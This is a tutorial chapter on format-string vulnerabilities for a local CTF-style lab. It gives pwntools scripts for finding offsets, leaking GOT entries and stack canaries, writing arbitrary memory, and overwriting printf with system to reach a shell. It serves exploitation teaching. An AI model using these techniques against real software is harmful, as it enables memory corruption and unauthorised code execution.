# 3. Format-string vulnerabilities

One missing `"%s"` turns `printf` into a memory reader, and `%n` makes it a memory writer. Format-string bugs are rarer in the wild than they used to be, but CTFs love them, and they're the cleanest way to learn what "arbitrary read and write" actually means.

> **Hands-on:** the guided versions are `python3 tutorial.py guide format` and `guide canary`.

## 3.1 Root cause

A format function expects a trusted format string plus a variable number of arguments:

```c
printf("%s: %d\n", name, score);
```

The vulnerable form passes attacker input as the format itself:

```c
char buf[128];
fgets(buf, sizeof(buf), stdin);
printf(buf);
```

The attacker controls directives. `printf` does not know how many real arguments the caller supplied; positional directives walk the variadic register-save/stack area anyway. This can disclose pointers or write through attacker-supplied addresses.

| Directive | Effect when no corresponding argument exists | Exploitation use |
|---|---|---|
| `%p` | Prints a machine word interpreted as a pointer | Stack/PIE/libc/heap/canary leaks |
| `%x`, `%lx` | Prints integer words | Raw leaks and layout discovery |
| `%s` | Dereferences a word as a C-string pointer | Arbitrary read when the argument is controlled |
| `%c` | Prints a character; field width controls output count | Advance the `%n` byte counter |
| `%n` | Writes the number of bytes printed so far as `int` | 4-byte write |
| `%hn` | Writes a 16-bit short | Two-byte writes with less output |
| `%hhn` | Writes one byte | Bytewise arbitrary write |
| `%ln` / `%lln` | Writes an unsigned-long-sized count | Full-width write, target dependent |

`%n` may be disabled in some fortified libc contexts, but ordinary CTF builds commonly permit it.

## 3.2 Positional arguments

`%7$p` selects the seventh variadic argument rather than consuming directives sequentially. On x86-64 SysV, early variadic words come from registers and later words from the stack. A buffer located on the stack eventually appears in that sequence.

Discover the offset rather than memorizing it:

```python
from pwn import *
io = process('./labs/bin/format')
io.sendlineafter(b'Enter a format string:\n', b'|'.join(
    f'%{i}$p'.encode() for i in range(1, 20)))
print(io.recvall().decode('latin-1'))
```

The lab limits input to 127 bytes, so query in smaller groups if needed. In a normal terminal:

```bash
printf 'AAAA.%6$p.%7$p.%8$p.%9$p\n' | ./labs/bin/format
```

Look for `0x41414141` or a fragment of your marker. The index at which the input buffer appears is the **format offset** used by `fmtstr_payload`. It depends on the calling function and compiler layout, not on ASLR.

Pwndbg confirms the arguments and memory directly:

```gdb
break printf if $rdi != 0
run
# At a vulnerable printf(buf), RDI points to the format.
x/s $rdi
x/40gx $rsp
telescope $rsp 40
```

For a more selective breakpoint, break on the source line or the call site in `main`, then inspect the upcoming call.

## 3.3 From leaks to a write

Suppose the input buffer starts at positional argument `N`. A payload can contain directives followed by aligned target addresses:

```text
[format and padding][address 0][address 1]...
```

The directive `% (N + padding_words) $hn` consumes an appended address as its argument and writes the current output count there. `fmtstr_payload` calculates the directives, padding, positional indices, and addresses.

### Runnable arbitrary-write lab

`labs/src/format.c` calls `printf(buf)`, then checks a global:

```c
unsigned long target;
...
printf(buf);
if (target == 0x1337)
    win();
```

Build without PIE so `target` has a fixed address. The complete solver is `labs/exploits/format.py`; its essential code is:

```python
from pwn import *

context.binary = elf = ELF('./labs/bin/format', checksec=False)
io = process(elf.path)
offset = 6  # Verify for your build; override the lab with OFFSET=N.
payload = fmtstr_payload(
    offset,
    {elf.sym.target: 0x1337},
    write_size='short',
)
io.sendlineafter(b'Enter a format string:\n', payload)
print(io.recvall().decode('latin-1'))
```

The write dictionary means “make the machine word at `target` equal `0x1337`.” `write_size='short'` lets pwntools use `%hn` writes and avoids printing billions of characters for large values. The exploit succeeds when the program prints `FORMAT_OK`.

If your compiler changes the stack layout:

```bash
python3 labs/exploits/format.py OFFSET=7
```

Do not change the binary's addresses to compensate for a wrong format offset; the positional index is the issue.

## 3.4 Discovering the offset automatically

`FmtStr` repeatedly sends payloads through a callback and infers the offset from responses. It is useful when manual marker searches are awkward, but each probe must use a fresh process/connection if the target exits.

```python
from pwn import *
context.binary = elf = ELF('./labs/bin/format', checksec=False)


def execute_fmt(payload):
    io = process(elf.path)
    io.sendlineafter(b'Enter a format string:\n', payload)
    data = io.recvall(timeout=1)
    io.close()
    return data

f = FmtStr(execute_fmt)
print(f.offset)
```

For a remote forking service, the callback opens and closes one connection per probe. Do not run automated probing against a single non-forking process whose state must be preserved.

## 3.5 Arbitrary reads

An appended address plus `%s` reads memory at that address. If marker discovery shows that the buffer starts at positional argument `N`, and an appended address starts `A` bytes into that buffer, its argument index is:

```text
index = N + A / word_size
```

`A` includes both the format directives and their padding, and must be aligned to the word size. On this 64-bit lab with the usual discovered offset `N=6`, placing the address 16 bytes into the buffer therefore selects `%8$s`:

```python
from pwn import *

context.binary = elf = ELF('./labs/bin/format', checksec=False)
io = process(elf.path)
offset = int(args.OFFSET or 6)
address_offset = 16
index = offset + address_offset // context.bytes

payload = f'%{index}$s.END'.encode()
payload = payload.ljust(address_offset, b'A') + p64(elf.got.puts)
io.sendlineafter(b'Enter a format string:\n', payload)
leak = io.recvuntil(b'.END', drop=True)
print(f'puts: {u64(leak[:8].ljust(8, bytes(1))):#x}')
```

Here the eight-byte format `%8$s.END` plus eight padding bytes puts the GOT address at byte offset 16. The lab's initial `puts` call has already resolved that GOT entry under lazy binding, so `%s` prints the resolved libc bytes up to the first NUL. `u64` restores a pointer value from those little-endian bytes; fewer than eight leaked bytes are zero-extended. Recheck `offset` if the compiled stack layout differs.

For repeated reads, pass a callback implementing this send/receive transaction to pwntools' `MemLeak`; it must return bytes for the requested address while keeping the target alive. The direct example above does not need a separate leak helper.

C-string semantics matter:

- `%s` stops at NUL, so pointer leaks are often truncated.
- An unmapped or unreadable address crashes the process.
- A pointer containing `0a` includes a newline if sent with `sendline`, which can truncate the input early.
- Addresses are stored little-endian. The format string precedes them because NUL bytes in a 64-bit address would terminate the format.

For a direct leak of a resolved function, `%p` at the right stack slot may be easier than `%s` on a GOT address. Use several leaks to distinguish module bases.

## 3.6 Writing wider values

A full 64-bit pointer can be written as four 16-bit chunks:

```text
value = 0x00007f12_3456abcd
writes:
  target + 0 ← 0xabcd
  target + 2 ← 0x3456
  target + 4 ← 0x7f12
  target + 6 ← 0x0000
```

`fmtstr_payload(offset, {address: value}, write_size='short')` handles this decomposition and sorts output counts efficiently. It may append overlapping writes or use byte writes when that produces a smaller payload.

The output count wraps at the width of each write. To write a smaller 16-bit value after a larger one, emit another full `0x10000` characters modulo 65536. This is why field widths and ordering matter.

## 3.7 GOT overwrite example

With partial RELRO and a known libc, a format-string arbitrary write can replace a future function's GOT entry:

```python
# Assumes a discovered offset, a libc base from another leak, and a later
# printf(attacker_controlled_string) call.
libc.address = puts_leak - libc.sym.puts
writes = {elf.got.printf: libc.sym.system}
payload = fmtstr_payload(offset, writes, write_size='short')
io.sendline(payload)
io.sendline(b'/bin/sh')  # If reached as printf('/bin/sh'), becomes system('/bin/sh').
```

This pattern works only if:

1. The binary is dynamically linked and imports the selected function.
2. That GOT slot is writable (typically partial RELRO, not full RELRO).
3. The exact libc supplies `system`.
4. The program later invokes that PLT entry with a controllable first argument.
5. Stack/lifetime behavior allows both the write and trigger stages.

Under full RELRO, the write faults on a read-only GOT page. Choose another writable code pointer or data-only target instead of repeating the same payload.

A non-PIE `win` overwrite may avoid libc entirely: replace a suitable GOT entry with `win`, then trigger that function. Confirm calling-convention and stack-alignment requirements.

## 3.8 Using a format leak to bypass a canary

`labs/src/canary.c` has two independent stages in one stack frame:

```c
fgets(buf, sizeof(buf), stdin);  /* Bounded first input */
printf(buf);                     /* Leak */
read(0, buf, 0x100);             /* Overflow */
```

The solver sends `%N$p`, parses the canary, then places it at offset 40 in the overflow:

```python
io.sendlineafter(b'Leak stage:\n', b'%11$p')  # Verify N for your build.
canary = int(io.recvline(), 16)
payload = flat(
    b'A' * 40,
    canary,
    b'B' * 8,
    ret,
    elf.sym.win,
)
io.sendafter(b'Overflow stage:\n', payload)
```

The canary normally ends in a zero byte on little-endian systems. `flat`/`p64` preserves all eight bytes, including NUL. Printing it as a pointer does not reveal the terminating NUL, but that byte is already known to be zero.

If `CANARY_POS=11` does not match your build, inspect positional leaks and pwndbg's `canary` value while stopped in `vuln`, then pass the correct position:

```bash
python3 labs/exploits/canary.py CANARY_POS=13
```

A wrong canary produces `*** stack smashing detected ***`, not a bad RIP offset.

## 3.9 Debugging and reliability checklist

- **No directives appear to work:** verify input reaches `printf(buf)`, not `printf("%s", buf)`.
- **Literal `%7$p` is printed:** a safe wrapper or format restriction may be present.
- **Wrong values:** distinguish 32-bit `%x` from 64-bit `%lx`/`%p`; positional word sizes matter.
- **Crash at `%s`:** the selected word is not a readable pointer. Start with `%p`.
- **Write hits the wrong address:** recheck positional offset, payload alignment, and appended-address indices.
- **SIGSEGV during `%n`:** target page is unmapped/read-only or address is malformed.
- **Payload truncated:** look for NUL/newline behavior in the input function; `fgets` accepts NUL from a pipe but string processing stops there.
- **Huge output/timeouts:** prefer `%hn`/`%hhn` and let pwntools optimize the write sequence.
- **Blind format string:** if output is not returned, use observable crashes/timing only in an authorized lab; a write primitive without feedback is much harder to calibrate.
